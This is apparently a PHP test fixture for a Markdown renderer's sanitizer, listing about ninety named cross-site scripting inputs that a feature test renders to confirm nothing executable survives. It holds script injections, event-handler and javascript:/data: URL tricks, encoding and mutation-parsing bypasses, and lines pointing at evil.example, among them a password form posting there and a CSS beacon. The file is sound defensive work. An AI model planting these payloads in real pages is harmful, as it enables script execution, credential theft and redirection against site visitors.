<?php

/**
 * Known attacks on a page body, name => Markdown.
 *
 * Whatever the `html` setting is, none of them may leave anything behind that
 * a browser runs or loads against the visitor: tests/Feature/RawHtmlTest.php
 * renders each one with an empty list and with a list, and looks at the
 * elements, attributes and addresses of the result.
 *
 * Add a case here when a new attack is known; no case is ever removed.
 */
return [
    // Script elements
    'script block' => "<script>alert(1)</script>\n",
    'script inline' => "Text <script>alert(1)</script> text\n",
    'script with src' => "<script src=\"https://evil.example/x.js\"></script>\n",
    'script upper case' => "<SCRIPT>alert(1)</SCRIPT>\n",
    'script with a space before the end' => "<script >alert(1)</script >\n",
    'script unclosed' => "<script>alert(1)\n\nText\n",
    'script nested in script' => "<scr<script>ipt>alert(1)</scr</script>ipt>\n",
    'script in an allowed element' => "<a href=\"/x\"><script>alert(1)</script>x</a>\n",
    'script after a comment trick' => "<!--><script>alert(1)</script>-->\n",
    'script in a conditional comment' => "<!--[if IE]><script>alert(1)</script><![endif]-->\n",
    'script in CDATA' => "<![CDATA[<script>alert(1)</script>]]>\n",
    'processing instruction' => "<?php echo 1; ?><?xml version=\"1.0\"?>\n",

    // Event attributes on elements a list may allow
    'onclick on a link' => "<a href=\"/x\" onclick=\"alert(1)\">x</a>\n",
    'onmouseover upper case' => "<a href=\"/x\" ONMOUSEOVER=\"alert(1)\">x</a>\n",
    'onerror on an image' => "<img src=\"x\" onerror=\"alert(1)\">\n",
    'onload on a body' => "<body onload=\"alert(1)\">\n",
    'event attribute without quotes' => "<a href=/x onclick=alert(1)>x</a>\n",
    'event attribute after a slash' => "<a href=\"/x\"/onclick=\"alert(1)\">x</a>\n",
    'event attribute with a line break' => "<a href=\"/x\" on\nclick=\"alert(1)\" onfocus\n=\"alert(1)\" autofocus>x</a>\n",
    'ontoggle on details' => "<details open ontoggle=\"alert(1)\"><summary>x</summary></details>\n",
    'style attribute' => "<a href=\"/x\" style=\"position:fixed;inset:0;background:url(javascript:alert(1))\">x</a>\n",
    'framework attributes' => "<a href=\"/x\" x-data=\"{}\" x-init=\"alert(1)\" x-on:click=\"alert(1)\" @click=\"alert(1)\" wire:click=\"destroy\" v-on:click=\"alert(1)\" hx-get=\"/admin\" data-action=\"delete\">x</a>\n",
    'id and name for DOM clobbering' => "<a id=\"config\" name=\"config\" href=\"/x\">x</a><img name=\"cookie\" src=\"/x.png\">\n",
    'style on a table cell' => "<table><tr><td style=\"position:fixed;inset:0;background:#fff\">x</td><th style=\"text-align:right;position:fixed\">y</th></tr></table>\n",
    'class on code and other Markdown elements' => "<code class=\"fixed inset-0\">x</code><p class=\"fixed inset-0\" id=\"app\">y</p><ol start=\"1\" onclick=\"alert(1)\"><li>z</li></ol>\n",
    'formaction on a button' => "<button formaction=\"javascript:alert(1)\">x</button>\n",

    // javascript: and other addresses
    'javascript link in raw HTML' => "<a href=\"javascript:alert(1)\">x</a>\n",
    'javascript link in Markdown' => "[x](javascript:alert(1))\n",
    'javascript link mixed case' => "<a href=\"JaVaScRiPt:alert(1)\">x</a> [x](JaVaScRiPt:alert(1))\n",
    'javascript link with entities' => "<a href=\"&#106;&#97;&#118;&#97;&#115;&#99;&#114;&#105;&#112;&#116;&#58;alert(1)\">x</a> [x](&#106;avascript&#58;alert(1))\n",
    'javascript link with a named colon' => "<a href=\"javascript&colon;alert(1)\">x</a> [x](javascript&colon;alert(1))\n",
    'javascript link with a tab inside' => "<a href=\"java\tscript:alert(1)\">x</a>\n",
    'javascript link with an encoded tab' => "<a href=\"jav&#x09;ascript:alert(1)\">x</a> <a href=\"jav&#x0A;ascript:alert(1)\">y</a>\n",
    'javascript link with leading space' => "<a href=\" javascript:alert(1)\">x</a> <a href=\"&#1;javascript:alert(1)\">y</a>\n",
    'javascript autolink' => "<javascript:alert(1)>\n",
    'javascript reference link' => "[x][y]\n\n[y]: javascript:alert(1)\n",
    'javascript image' => "![x](javascript:alert(1)) <img src=\"javascript:alert(1)\">\n",
    'vbscript link' => "<a href=\"vbscript:msgbox(1)\">x</a> [x](vbscript:msgbox(1))\n",
    'data link' => "<a href=\"data:text/html,<script>alert(1)</script>\">x</a> [x](data:text/html;base64,PHNjcmlwdD5hbGVydCgxKTwvc2NyaXB0Pg==)\n",
    'data svg image' => "<img src=\"data:image/svg+xml,<svg onload=alert(1)>\"> ![x](data:image/svg+xml;base64,PHN2ZyBvbmxvYWQ9YWxlcnQoMSk+)\n",
    'link with backslashes' => "<a href=\"\\\\evil.example/x\">x</a> <a href=\"/\\evil.example/x\">y</a>\n",
    'file link' => "<a href=\"file:///etc/passwd\">x</a> [x](file:///etc/passwd)\n",
    'javascript in srcset' => "<img src=\"/x.png\" srcset=\"javascript:alert(1) 1x, data:text/html,x 2x\">\n",
    'srcset with a comma before an empty port' => "<img src=\"/x.png\" srcset=\"https://example.com:,javascript:alert(1) 1x, //x:,data:text/html,x 2x\">\n",
    'attribute breaking out of a Markdown link' => "[x](/x\" onclick=\"alert(1))\n\n[x](/x \"t\\\" onclick=\\\"alert(1)\")\n",
    'attribute breaking out of an image text' => "![x\" onerror=\"alert(1)](/x.png)\n\n![x](/x.png \"t\\\" onerror=\\\"alert(1)\")\n",
    'tag in a code language' => "```\"><script>alert(1)</script>\ncode\n```\n",

    // Elements that can never be allowed
    'svg with onload' => "<svg onload=\"alert(1)\"><circle r=\"1\"/></svg>\n",
    'svg with script' => "<svg><script>alert(1)</script></svg>\n",
    'svg with a link' => "<svg><a xlink:href=\"javascript:alert(1)\"><text y=\"20\">x</text></a></svg>\n",
    'svg with animation' => "<svg><animate onbegin=\"alert(1)\" attributeName=\"x\" dur=\"1s\"/><set attributeName=\"href\" to=\"javascript:alert(1)\"/></svg>\n",
    'svg with foreignObject' => "<svg><foreignObject><iframe src=\"javascript:alert(1)\"></iframe></foreignObject></svg>\n",
    'math' => "<math><mtext><table><mglyph><style><!--</style><img title=\"--&gt;&lt;img src=1 onerror=alert(1)&gt;\">\n",
    'math with a link' => "<math href=\"javascript:alert(1)\">x</math>\n",
    'iframe' => "<iframe src=\"https://evil.example\"></iframe>\n",
    'iframe with srcdoc' => "<iframe srcdoc=\"<script>alert(1)</script>\"></iframe>\n",
    'iframe with javascript' => "<iframe src=\"javascript:alert(1)\"></iframe>\n",
    'style element' => "<style>body{display:none}</style>\n",
    'style with import' => "<style>@import url(https://evil.example/x.css);</style>\n",
    'style inline' => "Text <style>*{background:url(https://evil.example/log)}</style> text\n",
    'object' => "<object data=\"https://evil.example/x.swf\"></object>\n",
    'object with javascript' => "<object data=\"javascript:alert(1)\"></object>\n",
    'embed' => "<embed src=\"https://evil.example/x.swf\">\n",
    'form' => "<form action=\"https://evil.example\" method=\"post\"><input name=\"password\" type=\"password\"><button>Log in</button></form>\n",
    'form parts without a form' => "<input name=\"password\" autofocus onfocus=\"alert(1)\"><textarea></textarea><select><option>x</option></select><button type=\"submit\" form=\"logout\">x</button>\n",
    'base' => "<base href=\"https://evil.example/\">\n",
    'link element' => "<link rel=\"stylesheet\" href=\"https://evil.example/x.css\">\n",
    'meta refresh' => "<meta http-equiv=\"refresh\" content=\"0;url=https://evil.example\">\n",
    'template and slot' => "<template><script>alert(1)</script></template><slot name=\"x\"></slot>\n",
    'noscript breakout' => "<noscript><p title=\"</noscript><img src=x onerror=alert(1)>\">\n",
    'video and audio' => "<video src=\"x\" onerror=\"alert(1)\" autoplay><source src=\"x\" onerror=\"alert(1)\"></video><audio src=\"x\" onerror=\"alert(1)\"></audio>\n",
    'marquee and friends' => "<marquee onstart=\"alert(1)\">x</marquee><frameset onload=\"alert(1)\"></frameset><applet code=\"x\"></applet>\n",
    'custom element' => "<x-evil onclick=\"alert(1)\">x</x-evil>\n",

    // Nested and broken markup
    'unclosed link' => "<a href=\"/x\" onclick=\"alert(1)\"\n\nText\n",
    'unclosed attribute' => "<a href=\"/x onclick=alert(1)>x</a>\n\n<img src=\"x\n\nText \" onerror=\"alert(1)\">\n",
    'tag split over lines' => "<a\nhref=\"javascript:alert(1)\"\nonclick=\"alert(1)\"\n>x</a>\n",
    'two attributes of one name' => "<a href=\"/x\" href=\"javascript:alert(1)\">x</a>\n",
    'null byte in a tag' => "<scr\0ipt>alert(1)</scr\0ipt> <a href=\"java\0script:alert(1)\">x</a>\n",
    'less-than before a tag' => "<<script>alert(1)//<</script>\n",
    'tag inside an attribute' => "<a href=\"/x\" title=\"</a><script>alert(1)</script>\">x</a>\n",
    'end tag with attributes' => "<a href=\"/x\">x</a onclick=\"alert(1)\">\n",
    'img in a title' => "<title><img src=x onerror=alert(1)></title><textarea><img src=x onerror=alert(1)></textarea>\n",
    'comment that ends early' => "<!-- --!><script>alert(1)</script> -->\n\n<!--<script>alert(1)</script>\n",
    'table fostering' => "<table><a href=\"javascript:alert(1)\">x</a><tr><td><script>alert(1)</script></td></tr></table>\n",
    'select breakout' => "<select><style></select><img src=x onerror=alert(1)></style></select>\n",
    'plaintext and xmp' => "<xmp><script>alert(1)</script></xmp><plaintext><script>alert(1)</script>\n",
    'deeply nested' => str_repeat('<div>', 300).'<script>alert(1)</script><a href="javascript:alert(1)" onclick="alert(1)">x</a>'.str_repeat('</div>', 300)."\n",
    'unclosed formatting elements' => str_repeat('<b><i><a href="javascript:alert(1)" onclick="alert(1)">', 400)."x<script>alert(1)</script>\n",
    'html in a Markdown block' => "> <script>alert(1)</script>\n\n- <img src=x onerror=alert(1)>\n\n| a |\n| - |\n| <a href=\"javascript:alert(1)\" onclick=\"alert(1)\">x</a> |\n",
    'html after a long text' => str_repeat("Ein Satz, der die Seite lang macht.\n\n", 1200)."<script>alert(1)</script><a href=\"javascript:alert(1)\" onclick=\"alert(1)\">x</a>\n",
];
